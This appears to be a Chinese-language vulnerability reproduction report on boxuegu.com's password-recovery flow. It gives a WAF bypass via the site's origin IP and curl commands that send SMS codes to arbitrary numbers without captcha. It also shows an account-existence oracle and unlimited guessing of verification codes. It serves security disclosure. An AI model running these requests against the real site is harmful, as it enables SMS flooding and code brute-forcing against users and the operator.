# boxuegu 找回密码链三缺陷：sendemail 无滑块发码 + 账号口径不一致 + checkCode 无锁定无限试

## 前置条件
- 目标：www.boxuegu.com 源站 121.40.11.170（WAF 拦自动化代理/mitmproxy/Python urllib，必须 `curl --noproxy '*'` 直连源站并带 `Host: www.boxuegu.com`）
- 需带 header：`bxg-platform: pc`
- 无需登录态 / Cookie / Token
- 无需滑块验证码 validCode（sendemail 不校验该字段）

## 缺陷① 发码无滑块验证码 + 账号口径不一致
POST /online/user/auth/sendemail，body 传 `email=<纯数字手机号>`，不传 validCode 滑块字段仍成功。

```
curl --noproxy '*' -H 'Host: www.boxuegu.com' -H 'bxg-platform: pc' -H 'Content-Type: application/x-www-form-urlencoded' -X POST https://121.40.11.170/online/user/auth/sendemail --data 'email=13800138000'
```

- 期望：HTTP 200 `{"status":200,"message":"","result":"发送成功！"}`

口径不一致（跨接口 oracle）：
- `/online/user/valiAccount` body `username=13800138000` → `{"success":false,...}`（报不存在）
- 但 `/online/user/auth/sendemail` body `email=13800138000` → `"发送成功！"`（手机号通道仍发码）
- 即 valiAccount 报"不存在"的号码，sendemail 仍可对其下发验证码，绕过存在性判断对任意手机号发码。

对照（邮箱通道才做存在性判断）：
- `email=test@test.com` → `{"status":401,"message":"该账号不存在"}`

## 缺陷② checkCode 动态码无锁定无频控（无限凭据强度验证）
POST /online/verificationCode/checkCode，body 传 `phone=<手机号>&code=<码>`。

```
curl --noproxy '*' -H 'Host: www.boxuegu.com' -H 'bxg-platform: pc' -X POST https://121.40.11.170/online/verificationCode/checkCode --data 'phone=13900001111&code=000001'
```

- 连续 8 次错码（000001~000008），每次均 HTTP 200 `{"success":false,"errorMessage":"动态码不正确！"}`，无 429 / 无锁定 / 无冷却。
- code 传空 / 1位 / 5位 / 7位 / 非数字均统一回 "动态码不正确"，无法从文案判断位数，但校验分支可无限试。

## 判据
- sendemail 对 valiAccount 报不存在的手机号仍返回 `"发送成功！"` → 无滑块 + 账号口径不一致成立。
- checkCode 连续 8 次错码全部 200 且无锁定/429 → 无限凭据强度验证成立。

## 失败常见原因
- 走代理/带自动化 UA 被 WAF 拦（405 / SSL EOF）→ 必须 `curl --noproxy '*'` 直连 121.40.11.170 并带 `Host: www.boxuegu.com`、`bxg-platform: pc`。
- 忘记 Host 头 → 源站默认站点响应，接口 404 / 异常。
- 邮箱通道（email 含 @）会做存在性判断；手机号通道不判断，须用纯数字手机号。